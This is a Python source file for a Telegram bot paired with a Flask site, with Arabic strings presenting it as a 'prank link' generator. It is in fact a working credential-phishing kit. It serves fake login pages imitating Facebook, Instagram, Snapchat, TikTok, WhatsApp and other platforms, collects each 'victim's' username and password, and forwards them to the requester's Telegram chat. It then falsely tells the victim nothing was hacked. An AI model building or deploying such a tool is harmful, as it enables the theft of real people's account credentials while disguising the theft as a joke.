import os
import json
import base64
import threading
from datetime import datetime
from flask import Flask, request, render_template_string
import telebot
from telebot.types import ReplyKeyboardMarkup, KeyboardButton, InlineKeyboardMarkup, InlineKeyboardButton

# ================= الإعدادات =================
BOT_TOKEN = os.environ.get("BOT_TOKEN", "ضع_التوكن_هنا")
bot = telebot.TeleBot(BOT_TOKEN)
app = Flask(__name__)

PLATFORMS = {
    "facebook":  {"name": "فيسبوك",   "color": "#1877f2", "bg": "#f0f2f5"},
    "instagram": {"name": "إنستغرام", "color": "#e1306c", "bg": "#fafafa"},
    "snapchat":  {"name": "سناب شات", "color": "#fffc00", "bg": "#fffc00"},
    "telegram":  {"name": "تيليجرام", "color": "#0088cc", "bg": "#f5f5f5"},
    "tiktok":    {"name": "تيك توك",  "color": "#000000", "bg": "#ffffff"},
    "twitter":   {"name": "تويتر",    "color": "#1da1f2", "bg": "#f5f8fa"},
    "whatsapp":  {"name": "واتساب",   "color": "#25d366", "bg": "#ece5dd"},
}

# ================= كود البوت =================
def encode_payload(page, victim, chat_id):
    data = {"page": page, "victim": victim, "chat_id": chat_id, "time": datetime.now().isoformat()}
    return base64.urlsafe_b64encode(json.dumps(data, ensure_ascii=False).encode()).decode()

def decode_payload(t):
    try: return json.loads(base64.urlsafe_b64decode(t.encode()).decode())
    except: return None

@bot.message_handler(commands=["start"])
def start(m):
    kb = ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    for key, info in PLATFORMS.items():
        kb.add(KeyboardButton(info["name"]))
    bot.send_message(m.chat.id,
        "🎭 <b>بوت الروابط المزحة</b>\n\nاختر المنصة من الأزرار تحت 👇\nبعدها اكتب اسم الشخص اللي بتمزح معه.",
        parse_mode="HTML", reply_markup=kb)

# هنا السر: دالة تبحث عن المنصة اللي اخترتها
@bot.message_handler(func=lambda m: any(p["name"] in m.text for p in PLATFORMS.values()))
def choose_platform(m):
    # نبحث عن اسم المنصة في الأزرار
    page = next((k for k, v in PLATFORMS.items() if v["name"] in m.text), None)
    if page:
        msg = bot.send_message(m.chat.id, f"✅ اخترت: <b>{PLATFORMS[page]['name']}</b>\n\n✏️ اكتب الآن <b>اسم الشخص</b>:", parse_mode="HTML")
        bot.register_next_step_handler(msg, ask_victim, page)
    else:
        bot.send_message(m.chat.id, "⚠️ اختر المنصة من الأزرار.")

def ask_victim(m, page):
    # هذي الدالة هي اللي تولد الرابط وترسله
    victim = m.text.strip()
    if len(victim) > 50:
        bot.send_message(m.chat.id, "⚠️ الاسم طويل جداً")
        return
    
    token = encode_payload(page, victim, m.chat.id)
    
    # جلب رابط Render
    base_url = os.environ.get("RENDER_EXTERNAL_URL", "https://trollbot-bot.onrender.com")
    link = f"{base_url}/p/{page}?t={token}"
    
    text = (f"🎭 <b>تم توليد الرابط!</b>\n\n"
            f"👤 الضحية: <b>{victim}</b>\n"
            f"📱 المنصة: <b>{PLATFORMS[page]['name']}</b>\n\n"
            f"🔗 <code>{link}</code>\n\n"
            f"📋 <b>انسخ الرابط وأرسله لصديقك</b>")
    
    kb = InlineKeyboardMarkup()
    kb.add(InlineKeyboardButton("📋 فتح الرابط", url=link))
    bot.send_message(m.chat.id, text, parse_mode="HTML", reply_markup=kb)

@bot.message_handler(func=lambda m: True)
def other(m):
    bot.send_message(m.chat.id, "استخدم /start لاختيار منصة 😄")

# ================= كود الموقع =================
FAKE_PAGE = """
<!DOCTYPE html>
<html lang="ar" dir="rtl">
<head>
<meta charset="UTF-8">
<meta name="viewport" content="width=device-width,initial-scale=1.0">
<title>{{ platform }}</title>
<style>
  body{font-family:Arial,sans-serif;background:{{ bg }};display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0;padding:15px}
  .box{background:#fff;padding:35px 30px;border-radius:12px;box-shadow:0 4px 20px rgba(0,0,0,.15);width:100%;max-width:380px}
  h2{text-align:center;color:{{ color }};margin-bottom:25px;font-size:24px}
  input{width:100%;padding:14px;margin:8px 0;border:1px solid #ccc;border-radius:8px;font-size:16px;box-sizing:border-box}
  button{width:100%;padding:14px;margin-top:10px;border:none;border-radius:8px;background:{{ color }};color:{{ btn_text }};font-size:17px;font-weight:bold;cursor:pointer}
</style>
</head>
<body>
<div class="box">
  <h2>{{ platform }}</h2>
  <form method="POST" action="/capture">
    <input type="hidden" name="t" value="{{ token }}">
    <input type="text" name="user" placeholder="البريد أو الهاتف أو اسم المستخدم" required>
    <input type="password" name="pass" placeholder="كلمة المرور" required>
    <button type="submit">تسجيل الدخول</button>
  </form>
</div>
</body>
</html>
"""

@app.route("/")
def home():
    return "Bot is running!", 200

@app.route("/p/<platform>")
def show_platform(platform):
    if platform not in PLATFORMS: return "Not Found", 404
    info = PLATFORMS[platform]
    btn_text = "#000" if platform == "snapchat" else "#fff"
    return render_template_string(FAKE_PAGE, platform=info["name"], color=info["color"], bg=info["bg"], btn_text=btn_text, token=request.args.get("t", ""))

@app.route("/capture", methods=["POST"])
def capture():
    token = request.form.get("t", "")
    user = request.form.get("user", "")
    pwd = request.form.get("pass", "")
    data = decode_payload(token) or {}
    msg = (f"🎭 <b>مزحة جديدة!</b>\n\n👤 الضحية: <b>{data.get('victim','?')}</b>\n📱 المنصة: <b>{data.get('page','?')}</b>\n📝 كتب: <code>{user}</code>\n🔑 الباسوورد: <code>{pwd}</code>")
    target = data.get("chat_id")
    if target:
        try: bot.send_message(target, msg, parse_mode="HTML")
        except: pass
    return """<html dir="rtl"><body style="font-family:Arial;text-align:center;padding:50px;background:#000;color:#0f0"><h1>😂 أمزح معك!</h1><p>لم يُخترق أي شيء — مجرد مزحة 😅</p></body></html>"""

# ================= التشغيل =================
def run_bot():
    bot.infinity_polling()

if __name__ == "__main__":
    threading.Thread(target=run_bot, daemon=True).start()
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
